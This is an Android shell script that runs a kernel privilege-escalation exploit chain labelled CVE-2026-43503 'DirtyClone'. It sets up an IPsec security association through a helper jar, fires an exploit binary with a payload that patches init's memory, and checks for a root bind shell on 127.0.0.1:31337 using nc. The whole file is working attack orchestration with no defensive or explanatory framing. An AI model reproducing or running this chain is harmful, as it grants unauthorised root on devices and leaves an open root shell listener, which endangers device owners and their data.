#!/system/bin/sh
# CVE-2026-43503 DirtyClone page-cache write (temp uid 0, shell context).
#
# Chain:
#   1. ipsec-setup.jar runs via app_process as shell (uid 2000) and builds
#      the AES-GCM rfc4106 transport with the fixed 20 byte GRO key, exactly
#      like DirtyCloneActivity.newSa(). It prints one machine-readable IPSEC
#      line, then sleeps forever holding the SA objects alive (parked
#      parent: never kill it, the kernel SA dies with the process).
#   2. exp43503 reads the SA parameters from that line and runs the GRO
#      relay chain: probe, patch init's libbase log entry, fire the ESP
#      datagram, wait for the shell listener.
#   3. The root child listens on 127.0.0.1:31337. Verification runs `id`
#      through that listener and expects uid=0.
#
# One attempt per boot: the engine guards on "already patched" / "listener
# already active", and this runner re-verifies an existing listener first.
#
# Output contract: ROOT DONE | FAIL=<reason> | PARKED=1
# Root is per-boot: gone after reboot, no module, no manager needed.

WORK=/data/local/tmp/weback
A=$WORK/assets
LOG=$WORK/run43503.log
IPSEC_LOG=$WORK/ipsec43503.env

fail() {
    echo "FAIL=$1"
    exit 1
}

[ -x "$A/exp43503" ] || fail "exp43503_missing"
[ -f "$A/dc_payload_core.bin" ] || fail "dc_payload_missing"
[ -f "$A/ipsec-setup.jar" ] || fail "ipsec_setup_missing"

echo "[*] CVE-2026-43503 DirtyClone page-cache write (temp root, shell context)"

# Already rooted this boot? The listener survives, so verify and bail early.
if printf 'id\n' | timeout 5 toybox nc 127.0.0.1 31337 2>/dev/null | grep -q 'uid=0'; then
    echo "[OK] root listener already live (uid=0), nothing to do"
    echo "ROOT DONE"
    exit 0
fi

# Start the SA holder in the background. It stays alive after this runner
# exits; killing it would drop the SA.
rm -f "$IPSEC_LOG"
CLASSPATH="$A/ipsec-setup.jar" app_process / com.weback.ipsec.IpsecSetup \
    --mode 43503 >"$IPSEC_LOG" 2>&1 &
HELPER_PID=$!
echo "[*] ipsec-setup helper pid=$HELPER_PID (parked parent, do not kill)"

# Wait for the machine-readable SA line.
I=0
while [ $I -lt 40 ]; do
    if grep -q '^IPSEC mode=43503' "$IPSEC_LOG" 2>/dev/null; then
        break
    fi
    if grep -q '^IPSEC error=' "$IPSEC_LOG" 2>/dev/null; then
        cat "$IPSEC_LOG"
        fail "ipsec_setup_failed"
    fi
    I=$((I + 1))
    sleep 0.5
done
grep -q '^IPSEC mode=43503' "$IPSEC_LOG" || { cat "$IPSEC_LOG"; fail "ipsec_setup_timeout"; }

ENCAP_PORT=$(sed -n 's/.*encap_port=\([0-9]*\).*/\1/p' "$IPSEC_LOG" | head -1)
SPI=$(sed -n 's/.*spi=\(0x[0-9a-f]*\).*/\1/p' "$IPSEC_LOG" | head -1)
[ -n "$ENCAP_PORT" ] && [ -n "$SPI" ] || fail "ipsec_parse_failed"
echo "[OK] SA ready: encap=$ENCAP_PORT spi=$SPI"

# Fire the exploit. It waits for the shell listener (up to 5 s) and exits.
"$A/exp43503" --encap-port "$ENCAP_PORT" --spi "$SPI" \
    --core "$A/dc_payload_core.bin" >"$LOG" 2>&1
RC=$?
tail -5 "$LOG"
if [ $RC -ne 0 ]; then
    echo "[!!] exp43503 exit=$RC"
    fail "exploit_exit_$RC"
fi

# Verify through the root listener.
ID_OUT=$(printf 'id\n' | timeout 5 toybox nc 127.0.0.1 31337 2>/dev/null)
echo "$ID_OUT"
if echo "$ID_OUT" | grep -q 'uid=0'; then
    echo "[OK] uid=0 via 127.0.0.1:31337"
    echo "ROOT DONE"
    exit 0
fi
fail "no_root_listener"
